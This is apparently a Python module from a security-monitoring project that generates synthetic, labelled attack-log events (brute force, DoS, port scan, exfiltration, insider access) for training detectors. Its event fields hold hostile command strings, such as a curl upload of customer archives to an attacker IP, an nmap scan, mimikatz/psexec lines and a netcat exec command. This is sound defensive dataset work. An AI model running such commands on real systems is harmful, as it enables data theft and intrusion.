"""Multi-stage correlated attack scenarios for the synthetic dataset.

Each scenario is a template: pick assets/users/attacker, then emit a chain of
events with causal timestamps. A brute-force campaign, for example, chains:
failed logins -> success -> privilege escalation -> lateral movement -> data
exfiltration, all sharing one scenario_id so train/test splits never leak.
"""
from __future__ import annotations

import random
import uuid
from dataclasses import dataclass, field

from backend.dataset.environment import (
    ASSETS, USERS, ATTACKER_IPS, SUSPICIOUS_PROCESSES,
    WINDOWS_PROCESSES, LINUX_PROCESSES,
)

# helper maps
ASSET_BY_HOST = {a.hostname: a for a in ASSETS}
USER_BY_NAME = {u.username: u for u in USERS}


@dataclass
class EventDraft:
    """Pre-database event record (dict-ready)."""
    offset_seconds: float          # seconds after scenario start
    src_ip: str
    dst_ip: str
    src_port: int
    dst_port: int
    protocol: str
    src_hostname: str
    dst_hostname: str
    username: str
    event_type: str
    auth_status: str
    failed_login_count: int
    request_count: int
    data_transferred_mb: float
    process_name: str | None
    process_cmdline: str | None
    severity: str
    attack_category: str
    is_attack: bool


@dataclass
class ScenarioResult:
    scenario_id: str
    category: str
    events: list[EventDraft] = field(default_factory=list)


def _ephemeral_port(rng: random.Random) -> int:
    return rng.randint(32768, 60999)


def _external_src(rng: random.Random):
    ip = rng.choice(ATTACKER_IPS)
    return ip, "external-host"


def _target_asset(rng: random.Random, asset_type: str | None = None):
    pool = [a for a in ASSETS if a.zone != "INTERNAL"] if asset_type is None else \
           [a for a in ASSETS if a.asset_type == asset_type]
    return rng.choice(pool)


def _internal_ws(rng: random.Random):
    return rng.choice([a for a in ASSETS if a.asset_type == "Employee Workstation"])


def _pick_user(rng: random.Random, department: str | None = None):
    pool = [u for u in USERS if not u.username.startswith("svc_")]
    if department:
        dpool = [u for u in pool if u.department == department]
        if dpool:
            pool = dpool
    return rng.choice(pool)


# ── Scenario builders ───────────────────────────────────────────────────────

def brute_force_chain(rng: random.Random) -> ScenarioResult:
    """Brute force -> successful auth -> privilege escalation -> lateral movement."""
    sid = f"BF-{uuid.uuid4().hex[:8]}"
    attacker_ip, _ = _external_src(rng)
    target = _target_asset(rng, "Authentication Server")
    victim = _pick_user(rng)
    t = 0.0
    events: list[EventDraft] = []

    n_fail = rng.randint(40, 220)
    for i in range(n_fail):
        events.append(EventDraft(
            offset_seconds=t, src_ip=attacker_ip, dst_ip=target.ip,
            src_port=_ephemeral_port(rng), dst_port=rng.choice([389, 636]),
            protocol=rng.choice(["TCP"]),
            src_hostname="external-host", dst_hostname=target.hostname,
            username=victim.username, event_type="authentication",
            auth_status="FAILED", failed_login_count=i + 1,
            request_count=1, data_transferred_mb=round(rng.uniform(0.001, 0.01), 4),
            process_name="sshd", process_cmdline=None,
            severity="MEDIUM", attack_category="BRUTE_FORCE", is_attack=True))
        t += rng.uniform(0.3, 5.0)

    # eventual success
    events.append(EventDraft(
        offset_seconds=t, src_ip=attacker_ip, dst_ip=target.ip,
        src_port=_ephemeral_port(rng), dst_port=636, protocol="TCP",
        src_hostname="external-host", dst_hostname=target.hostname,
        username=victim.username, event_type="authentication",
        auth_status="SUCCESS", failed_login_count=n_fail,
        request_count=1, data_transferred_mb=0.005,
        process_name="sshd", process_cmdline=None,
        severity="HIGH", attack_category="UNAUTHORIZED_ACCESS", is_attack=True))
    t += rng.uniform(30, 600)

    # privilege escalation on the auth/admin box
    admin_box = ASSET_BY_HOST["adm-01"]
    proc = rng.choice(["mimikatz.exe", "psexec.exe"])
    events.append(EventDraft(
        offset_seconds=t, src_ip=target.ip, dst_ip=admin_box.ip,
        src_port=_ephemeral_port(rng), dst_port=5985, protocol="TCP",
        src_hostname=target.hostname, dst_hostname=admin_box.hostname,
        username=victim.username, event_type="process_execution",
        auth_status="N/A", failed_login_count=0,
        request_count=1, data_transferred_mb=round(rng.uniform(0.5, 5.0), 2),
        process_name=proc, process_cmdline=f"{proc} -escalate -target {admin_box.hostname}",
        severity="CRITICAL", attack_category="PRIVILEGE_ESCALATION", is_attack=True))
    t += rng.uniform(60, 900)

    # lateral movement to a workstation / DB
    dest = rng.choice([a for a in ASSETS if a.asset_type in
                       ("Employee Workstation", "Customer Database Server")])
    events.append(EventDraft(
        offset_seconds=t, src_ip=admin_box.ip, dst_ip=dest.ip,
        src_port=_ephemeral_port(rng), dst_port=3389 if "Workstation" in dest.asset_type else 5432,
        protocol="TCP", src_hostname=admin_box.hostname, dst_hostname=dest.hostname,
        username=victim.username, event_type="remote_session",
        auth_status="SUCCESS", failed_login_count=0,
        request_count=rng.randint(1, 5), data_transferred_mb=round(rng.uniform(0.1, 2.0), 2),
        process_name="wmiexec.py" if "Workstation" in dest.asset_type else "psql",
        process_cmdline=None,
        severity="HIGH", attack_category="LATERAL_MOVEMENT", is_attack=True))

    return ScenarioResult(sid, "BRUTE_FORCE_CHAIN", events)


def dos_burst(rng: random.Random) -> ScenarioResult:
    sid = f"DOS-{uuid.uuid4().hex[:8]}"
    attacker_ip, _ = _external_src(rng)
    target = _target_asset(rng, "Internet Banking Server")
    events = []
    t = 0.0
    for i in range(rng.randint(300, 900)):
        events.append(EventDraft(
            offset_seconds=t, src_ip=attacker_ip, dst_ip=target.ip,
            src_port=_ephemeral_port(rng), dst_port=443, protocol=rng.choice(["TCP", "UDP"]),
            src_hostname="external-host", dst_hostname=target.hostname,
            username="anonymous", event_type="http_request",
            auth_status="N/A", failed_login_count=0,
            request_count=rng.randint(50, 400), data_transferred_mb=round(rng.uniform(0.01, 0.5), 3),
            process_name="nginx", process_cmdline=None,
            severity="HIGH", attack_category="DOS", is_attack=True))
        t += rng.uniform(0.005, 0.2)
    return ScenarioResult(sid, "DOS_BURST", events)


def port_scan(rng: random.Random) -> ScenarioResult:
    sid = f"PS-{uuid.uuid4().hex[:8]}"
    attacker_ip, _ = _external_src(rng)
    victims = rng.sample([a for a in ASSETS if a.zone in ("DMZ", "CORE")], k=rng.randint(1, 3))
    events = []
    t = 0.0
    for v in victims:
        for port in rng.sample(range(1, 1024), k=rng.randint(20, 80)):
            events.append(EventDraft(
                offset_seconds=t, src_ip=attacker_ip, dst_ip=v.ip,
                src_port=_ephemeral_port(rng), dst_port=port, protocol="TCP",
                src_hostname="external-host", dst_hostname=v.hostname,
                username="anonymous", event_type="connection_attempt",
                auth_status="N/A", failed_login_count=0,
                request_count=1, data_transferred_mb=0.0,
                process_name="nmap", process_cmdline=f"nmap -sS -p1-1024 {v.ip}",
                severity="MEDIUM", attack_category="PORT_SCAN", is_attack=True))
            t += rng.uniform(0.02, 0.5)
    return ScenarioResult(sid, "PORT_SCAN", events)


def exfiltration(rng: random.Random) -> ScenarioResult:
    sid = f"EX-{uuid.uuid4().hex[:8]}"
    db = rng.choice([a for a in ASSETS if a.asset_type == "Customer Database Server"])
    attacker_ip, _ = _external_src(rng)
    insider = _pick_user(rng, "IT Operations")
    events = []
    t = 0.0
    # suspicious staging process first
    events.append(EventDraft(
        offset_seconds=t, src_ip=db.ip, dst_ip=db.ip,
        src_port=0, dst_port=0, protocol="LOCAL",
        src_hostname=db.hostname, dst_hostname=db.hostname,
        username=insider.username, event_type="process_execution",
        auth_status="N/A", failed_login_count=0, request_count=1,
        data_transferred_mb=round(rng.uniform(0.01, 0.2), 3),
        process_name="python3",
        process_cmdline="python3 /tmp/.h/stage_dump.py --table customers",
        severity="HIGH", attack_category="SUSPICIOUS_PROCESS", is_attack=True))
    t += rng.uniform(120, 1800)
    # bulk transfer to external
    for i in range(rng.randint(3, 12)):
        events.append(EventDraft(
            offset_seconds=t, src_ip=db.ip, dst_ip=attacker_ip,
            src_port=0, dst_port=rng.choice([443, 22, 8443]), protocol="TCP",
            src_hostname=db.hostname, dst_hostname="external-host",
            username=insider.username, event_type="file_transfer",
            auth_status="N/A", failed_login_count=0, request_count=1,
            data_transferred_mb=round(rng.uniform(80, 900), 2),
            process_name="curl",
            process_cmdline=f"curl -T customers_{i}.7z https://{attacker_ip}/u",
            severity="CRITICAL", attack_category="DATA_EXFILTRATION", is_attack=True))
        t += rng.uniform(30, 300)
    return ScenarioResult(sid, "EXFILTRATION", events)


def insider_unauthorized_access(rng: random.Random) -> ScenarioResult:
    sid = f"UA-{uuid.uuid4().hex[:8]}"
    ws = _internal_ws(rng)
    db = rng.choice([a for a in ASSETS if a.asset_type == "Customer Database Server"])
    user = _pick_user(rng)
    events = []
    t = 0.0
    # after-hours access to customer DB without authorization
    events.append(EventDraft(
        offset_seconds=t, src_ip=ws.ip, dst_ip=db.ip,
        src_port=_ephemeral_port(rng), dst_port=5432, protocol="TCP",
        src_hostname=ws.hostname, dst_hostname=db.hostname,
        username=user.username, event_type="database_access",
        auth_status="SUCCESS", failed_login_count=0,
        request_count=rng.randint(20, 200),
        data_transferred_mb=round(rng.uniform(0.5, 40), 2),
        process_name="psql", process_cmdline=None,
        severity="MEDIUM", attack_category="UNAUTHORIZED_ACCESS", is_attack=True))
    t += rng.uniform(60, 600)
    # suspicious process on the workstation
    proc = rng.choice(["mimikatz.exe", "nc"])
    events.append(EventDraft(
        offset_seconds=t, src_ip=ws.ip, dst_ip=ws.ip,
        src_port=0, dst_port=0, protocol="LOCAL",
        src_hostname=ws.hostname, dst_hostname=ws.hostname,
        username=user.username, event_type="process_execution",
        auth_status="N/A", failed_login_count=0, request_count=1,
        data_transferred_mb=0.0,
        process_name=proc, process_cmdline=f"{proc} -i -e 10.20.2.10",
        severity="HIGH", attack_category="SUSPICIOUS_PROCESS", is_attack=True))
    return ScenarioResult(sid, "UNAUTHORIZED_ACCESS", events)


SCENARIO_BUILDERS = {
    "BRUTE_FORCE_CHAIN": brute_force_chain,
    "DOS_BURST": dos_burst,
    "PORT_SCAN": port_scan,
    "EXFILTRATION": exfiltration,
    "UNAUTHORIZED_ACCESS": insider_unauthorized_access,
}
